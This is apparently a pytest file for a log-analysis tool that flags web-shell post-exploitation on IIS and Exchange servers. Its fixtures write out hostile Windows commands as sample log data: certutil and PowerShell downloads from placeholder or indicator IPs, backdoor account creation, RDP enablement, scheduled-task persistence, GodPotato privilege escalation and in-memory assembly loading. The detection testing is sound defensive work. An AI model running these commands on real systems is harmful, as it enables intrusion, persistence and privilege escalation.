from __future__ import annotations

from pathlib import Path

from nemesiissweep import events
from nemesiissweep.indicators import IOC_IPS
from nemesiissweep.model import Coverage, Severity
from nemesiissweep.timeutil import DEFAULT_SINCE

from .conftest import CMD, MSBUILD, W3WP, sysmon, write_jsonl

G_W3WP, G_CMD, G_MSB = "1-w3wp", "2-cmd", "3-msbuild"


def run(path: Path) -> list:  # type: ignore[type-arg]
    return events.analyse([path], Coverage(), DEFAULT_SINCE)


def by_rule(found: list) -> dict:  # type: ignore[type-arg]
    return {f.rule_id: f for f in found}


def test_msbuild_through_cmd(tmp_path: Path) -> None:
    rows = [
        sysmon(G_W3WP, W3WP, 'w3wp.exe -ap "MSExchangeOWAAppPool"'),
        sysmon(G_CMD, CMD, "cmd /c start msbuild", parent_guid=G_W3WP, parent_image=W3WP),
        sysmon(
            G_MSB,
            MSBUILD,
            r"MSBuild.exe C:\ProgramData\DeviceHealth_0a1b2c3d4e\project.xml",
            parent_guid=G_CMD,
            parent_image=CMD,
        ),
    ]
    found = by_rule(run(write_jsonl(tmp_path / "s.jsonl", rows)))
    assert found["NSW400"].severity is Severity.HIGH
    assert "through cmd.exe" in found["NSW400"].detail
    assert "NSW401" in found


def test_msbuild_direct(tmp_path: Path) -> None:
    rows = [sysmon(G_MSB, MSBUILD, "MSBuild.exe p.xml", parent_image=W3WP)]
    found = by_rule(run(write_jsonl(tmp_path / "s.jsonl", rows)))
    assert "directly" in found["NSW400"].detail


def test_compiler_is_low(tmp_path: Path) -> None:
    rows = [
        sysmon(
            "9",
            r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe",
            "vbc.exe /noconfig @x.cmdline",
            parent_image=W3WP,
        )
    ]
    found = run(write_jsonl(tmp_path / "s.jsonl", rows))
    assert [(f.rule_id, f.severity) for f in found] == [("NSW402", Severity.LOW)]


def test_escalation_under_w3wp(tmp_path: Path) -> None:
    cert = "certutil -urlcache -split -f hxxp://192.0.2.50/a.bin C:\\Windows\\Temp\\a.bin".replace(
        "hxxp", "http"
    )
    rows = [
        sysmon(G_W3WP, W3WP, "w3wp.exe"),
        sysmon(G_CMD, CMD, "cmd /c " + cert, parent_guid=G_W3WP, parent_image=W3WP),
        sysmon("4", r"C:\Windows\System32\certutil.exe", cert, parent_guid=G_CMD, parent_image=CMD),
        sysmon("5", r"C:\Windows\System32\certutil.exe", cert + " ", parent_image=r"C:\Windows\explorer.exe"),
    ]
    found = [f for f in run(write_jsonl(tmp_path / "s.jsonl", rows)) if f.rule_id == "NSW403"]
    sev = sorted(f.severity for f in found)
    assert sev == [Severity.MEDIUM, Severity.HIGH, Severity.HIGH]
    assert any("descends from w3wp.exe" in f.detail for f in found)


def test_4688_csv_hex_pids(tmp_path: Path) -> None:
    p = tmp_path / "sec.csv"
    p.write_text(
        "EventID,TimeCreated,Computer,NewProcessId,ProcessId,NewProcessName,ParentProcessName,CommandLine\n"
        "4688,2026-12-12T14:03:00Z,WEB01,0x1f4,0x64,C:\\Windows\\System32\\inetsrv\\w3wp.exe,"
        "C:\\Windows\\System32\\svchost.exe,w3wp.exe\n"
        "4688,2026-12-12T14:03:05Z,WEB01,0x200,0x1f4,C:\\Windows\\System32\\cmd.exe,"
        "C:\\Windows\\System32\\inetsrv\\w3wp.exe,"
        '"cmd /c echo|set /p=TVqQAAMAAAAE>>C:\\Windows\\Temp\\x.b64"\n'
        "4688,2026-12-12T14:03:09Z,WEB01,0x210,0x200,C:\\Windows\\System32\\net.exe,"
        "C:\\Windows\\System32\\cmd.exe,net stop MSSQLSERVER /y\n",
        encoding="utf-8",
    )
    found = by_rule(run(p))
    assert found["NSW404"].severity is Severity.HIGH
    assert found["NSW407"].severity is Severity.HIGH  # cmd -> w3wp resolved by pid 0x200 -> 0x1f4
    assert "NSW401" in found


def test_pid_reuse_does_not_invent_lineage(tmp_path: Path) -> None:
    p = tmp_path / "sec.csv"
    p.write_text(
        "EventID,TimeCreated,Computer,NewProcessId,ProcessId,NewProcessName,ParentProcessName,CommandLine\n"
        "4688,2026-12-12T10:00:00Z,WEB01,0x300,0x4,C:\\Windows\\System32\\inetsrv\\w3wp.exe,,w3wp\n"
        "4688,2026-12-12T11:00:00Z,WEB01,0x300,0x4,C:\\Windows\\explorer.exe,,explorer\n"
        "4688,2026-12-12T11:05:00Z,WEB01,0x310,0x300,C:\\Windows\\System32\\certutil.exe,"
        "C:\\Windows\\explorer.exe,certutil -urlcache -f http://192.0.2.9/x x\n",
        encoding="utf-8",
    )
    f = by_rule(run(p))["NSW403"]
    assert f.severity is Severity.MEDIUM


def test_account_remote_and_task_rules(tmp_path: Path) -> None:
    rows = [
        sysmon(G_W3WP, W3WP, "w3wp.exe"),
        sysmon(
            "a",
            r"C:\Windows\System32\net.exe",
            "net user svc_helper P@ss /add",
            parent_guid=G_W3WP,
            parent_image=W3WP,
        ),
        sysmon(
            "b",
            r"C:\Windows\System32\reg.exe",
            r'reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t '
            r"REG_DWORD /d 0 /f",
            parent_guid=G_W3WP,
            parent_image=W3WP,
        ),
        sysmon(
            "c",
            r"C:\Windows\System32\takeown.exe",
            r"takeown /f C:\Windows\WinSxS\amd64_x /r /d y",
            parent_image=r"C:\Windows\System32\svchost.exe",
        ),
        sysmon(
            "d",
            r"C:\Windows\System32\schtasks.exe",
            r'schtasks /create /tn "\Microsoft\Windows\DeviceHealth\D41" /tr x /sc once /st 00:00',
            parent_image=r"C:\Windows\System32\svchost.exe",
        ),
        sysmon(
            "e",
            r"C:\Users\Public\GodPotato.exe",
            "GodPotato.exe -cmd whoami",
            parent_image=r"C:\Windows\System32\svchost.exe",
        ),
        sysmon(
            "f", r"C:\Windows\Temp\iisexpress_worker.exe", "iisexpress_worker.exe -o relay", parent_image=W3WP
        ),
        sysmon(
            "g",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -c [System.Reflection.Assembly]::Load($b)",
            parent_image=W3WP,
        ),
    ]
    found = by_rule(run(write_jsonl(tmp_path / "s.jsonl", rows)))
    assert found["NSW408"].severity is Severity.HIGH
    assert found["NSW409"].severity is Severity.HIGH
    assert found["NSW406"].severity is Severity.MEDIUM
    assert found["NSW411"].severity is Severity.HIGH
    assert found["NSW405"].severity is Severity.HIGH
    assert found["NSW410"].severity is Severity.HIGH
    assert found["NSW412"].severity is Severity.HIGH


def test_security_account_events(tmp_path: Path) -> None:
    rows: list[dict[str, object]] = [
        {
            "EventID": 4720,
            "TimeCreated": "2026-12-12T14:04:00Z",
            "TargetUserName": "nmsadm",
            "Computer": "EXCH01",
        },
        {
            "EventID": 4732,
            "TimeCreated": "2026-12-12T14:04:01Z",
            "TargetUserName": "Administrators",
            "TargetSid": "S-1-5-32-544",
            "MemberSid": "S-1-5-21-1-2-3-1009",
            "Computer": "EXCH01",
        },
        {
            "EventID": 4720,
            "TimeCreated": "2026-11-01T00:00:00Z",
            "TargetUserName": "old",
            "Computer": "EXCH01",
        },
        {
            "EventID": 4698,
            "TimeCreated": "2026-12-12T14:04:02Z",
            "TaskName": r"\Microsoft\Windows\DeviceHealth\D7",
        },
    ]
    found = run(write_jsonl(tmp_path / "s.jsonl", rows))
    ids = sorted(f.rule_id for f in found)
    assert ids == ["NSW411", "NSW413", "NSW414", "NSW415"]


def test_winlogbeat_layout_and_ioc(tmp_path: Path) -> None:
    ioc = sorted(IOC_IPS)[0]
    rows: list[dict[str, object]] = [
        {
            "@timestamp": "2026-12-12T14:03:10.123Z",
            "host": {"name": "exch01"},
            "winlog": {
                "event_id": 1,
                "computer_name": "EXCH01",
                "event_data": {
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "CommandLine": f"powershell iwr http://{ioc}/data.js -H @{{'X-ATOUXL'='u'}}",
                    "ParentImage": W3WP,
                },
            },
        }
    ]
    found = by_rule(run(write_jsonl(tmp_path / "w.jsonl", rows)))
    assert found["NSW415"].severity is Severity.HIGH
    assert "X-ATOUXL" in found["NSW415"].detail
    assert ioc not in found["NSW415"].detail
    assert found["NSW401"].where.startswith("exch01")


def test_duplicates_are_counted(tmp_path: Path) -> None:
    rows = [sysmon(str(i), CMD, "cmd /c whoami", parent_image=W3WP) for i in range(5)]
    found = run(write_jsonl(tmp_path / "s.jsonl", rows))
    assert len(found) == 1 and found[0].count == 5


def test_cycle_guard(tmp_path: Path) -> None:
    rows = [
        sysmon("x", CMD, "cmd /c a", parent_guid="y"),
        sysmon("y", CMD, "cmd /c b", parent_guid="x"),
    ]
    assert run(write_jsonl(tmp_path / "s.jsonl", rows)) == []


def test_bad_json(tmp_path: Path) -> None:
    import pytest

    from nemesiissweep.errors import InputError

    p = tmp_path / "bad.jsonl"
    p.write_text('{"EventID": 1}\n{not json\n', encoding="utf-8")
    with pytest.raises(InputError):
        run(p)
